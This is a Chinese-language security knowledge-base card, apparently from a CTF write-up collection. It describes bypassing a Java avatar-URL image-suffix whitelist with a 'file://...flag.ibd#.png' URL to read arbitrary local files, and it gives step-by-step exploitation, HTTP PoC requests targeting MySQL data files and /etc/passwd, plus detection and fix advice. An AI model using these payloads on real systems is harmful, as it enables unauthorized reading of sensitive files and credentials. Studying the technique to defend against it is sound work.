---
id: web-generic-ssrf-java-file-url-fragment-suffix-avatar-read
title: Java 头像 URL 用 file:// 的 URL fragment 绕过图片后缀白名单：任意文件读取与 InnoDB 表空间取 flag
type: scenario
domain: web
path: web/generic/ssrf
technique: java-url-file-fragment-suffix-check-bypass-avatar-file-read
tags:
- web
- ssrf
- file-read
- java
- url-parsing
- fragment
- whitelist-bypass
- avatar
- innodb
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1163
  verified_at: '2026-12-13T14:27:51+08:00'
  notes: 已对照原文核对：file 协议加 fragment 满足 .png 后缀校验并读取 flag.ibd 回显 base64 的链路与原文一致；已修正被 YAML 注释截断的标题并删除 null 别名
url: /docs/web/generic/ssrf/web-generic-ssrf-java-file-url-fragment-suffix-avatar-read/
draft: false
kb_aliases:
- Java URL file 协议任意文件读取
- fragment 绕过后缀校验
- 头像 URL 白名单绕过
- flag.ibd 读取
- java.net.URL fragment 绕过
- 头像接口文件读取
---

## 一句话结论

Java 接口用用户提交的 URL 拉取头像且要求“图片后缀”（如 `.png`）时，`{"url":"file:///var/lib/mysql/<dbname>/flag.ibd#.png"}` 可以同时满足两方语义：后缀校验看到字符串以 `.png` 结尾而放行，`java.net.URL` 把 `#` 之后当 fragment、真正读取的仍是 `flag.ibd`；随后 `getUserAvatar` 把拉取到的内容 base64 返回，形成任意文件读取，原文据此从 MySQL InnoDB 表空间 `flag.ibd` 中搜出 flag（同一入口也能用目录路径列举目录结构）。

## 原理

- **后缀校验与实际读取的对象不同**：接口对 `url` 字符串做图片后缀检查（如 `endsWith(".png")` 或取最后一个 `.` 之后比较），`...#.png` 使字符串后缀为 `.png` 而通过；而 `java.net.URL` 解析时 `#` 后是 fragment，不参与协议定位——`file:///var/lib/mysql/<dbname>/flag.ibd#.png` 的 `getPath()` 仍是 `/var/lib/mysql/<dbname>/flag.ibd`，`file:` 协议处理器打开的就是该文件。
- **file 协议被透传**：服务端用 `URL.openConnection()/openStream()` 或等价组件抓取用户 URL，未把协议收窄到 http/https，`file:` 因此直接读本地文件系统；`file://` 指向目录时还能列出目录结构（原文所述），便于定位目标文件。
- **回读通道**：`updateAvatarV1` 保存成功后，`getUserAvatar` 返回头像内容的 base64 编码——读取到的文件字节被“当作头像”回显，攻击者解码即可拿到原文，不需要盲猜。
- **为什么读 .ibd**：MySQL InnoDB 的每表表空间文件包含行数据；flag 存在表里时（本例 `<dbname>.flag` 表），直接读 `flag.ibd` 后在字节流中搜索 flag 特征串 即可，无需经 SQL 权限。
- **与 curl/pathinfo 绕过同源**：二者都是“白名单校验的是字符串后缀，实际请求的是 URL 解析后的真实路径”；差别在 Java `URL` 的 fragment 语义与 PHP `pathinfo` 的行为。

## 触发条件

- Java 后端接收用户 URL（头像/远程图片）并用 `java.net.URL`/`openStream` 等抓取，未限制协议为 http/https（`file:` 可达）。
- 校验只检查 URL 字符串的图片后缀（`.png/.jpg` 等），且对 fragment/query 不做剥离或 canonical 检查。
- 抓取结果被保存/返回（本例 `getUserAvatar` 返回 base64），可回读文件内容。
- Web 进程对目标文件可读（如 MySQL 数据目录）。

## 利用步骤

1. 注册并登录普通用户，找到 `updateAvatarV1`（更新头像 URL）与 `getUserAvatar`（读取头像）接口。
2. 先用 `file:///var/lib/mysql/<dbname>#.png` 之类的目录 URL 让服务端列举目录结构，确认 `file:` 可达并定位 flag 所在文件。
3. 提交 `POST /api/v1/users/updateAvatarV1`，body `{"url":"file:///var/lib/mysql/<dbname>/flag.ibd#.png"}`。
4. 请求 `GET /api/v1/users/getUserAvatar` 得到 base64 字符串，解码后在字节流中搜索 flag 特征串，取出 flag。
5. 任意文件读取同理：把路径换成 `/etc/passwd`、源码或配置等（目录路径用于列举）。

## PoC

```http
POST /api/v1/users/updateAvatarV1 HTTP/1.1
Host: target
Content-Type: application/json
Cookie: JSESSIONID=<普通用户会话>

{"url":"file:///var/lib/mysql/<dbname>#.png"}
```

```http
POST /api/v1/users/updateAvatarV1 HTTP/1.1
Host: target
Content-Type: application/json
Cookie: JSESSIONID=<普通用户会话>

{"url":"file:///var/lib/mysql/<dbname>/flag.ibd#.png"}
```

```http
GET /api/v1/users/getUserAvatar HTTP/1.1
Host: target
Cookie: JSESSIONID=<普通用户会话>
```

响应为头像内容的 base64；解码（必要时多次解码）后在字节流中搜索 flag 特征串。原文以此思路取得 flag；具体响应包裹格式按目标为准。

## 变体与关联

- **同 trick 的 PHP/curl 版**：`[[web-generic-ssrf-curl-pathinfo-extension-windows-fragment-query-bypass]]` 用 `?.jpg`/`#.jpg` 绕过 `pathinfo` 后缀白名单在 Windows libcurl 下读 win.ini；本卡是 Java `java.net.URL` + `file:`，平台与解析器不同。
- **无后缀校验的 file:// 读取**：`[[upload-api-fileurl-ssrf-file-read]]` 远程文件接口直接透传 `file://`；本卡多了一层“后缀白名单”的绕过。
- **fragment 截断白名单**：`[[web-generic-ssrf-fragment-double-urlencode-allowlist-bypass]]` 用 fragment 截断主机白名单，机制相近（URL 各段语义不一致），目标不同（主机 vs 后缀）。
- **MySQL 表空间取证**：同类“直接读 .ibd 搜数据”也可用于无 SQL 权限时从磁盘层取库内敏感数据。

## 检测与防御

- **修复**：协议白名单只允许 `http/https`；对 URL 做 canonical 解析后再校验 scheme/host/path，剥离并拒绝 fragment/query 参与后缀判断；头像拉取限制为受信域名与图片 MIME（按内容嗅探，而非字符串后缀）。
- **访问控制**：`getUserAvatar` 只返回本用户上传并经处理的图片，不原样回显任意抓取内容；Web 进程无 MySQL 数据目录读权限（不给 www-data 读 `/var/lib/mysql`），数据库文件权限收敛。
- **检测**：请求体 `url` 含 `file:`、`#.png`、`..` 或指向 `/var/lib/mysql` 等敏感路径；头像读取接口返回异常大的 base64/非图片 MIME；审计同一用户短时间内“更新头像 URL + 读取头像”的异常组合。
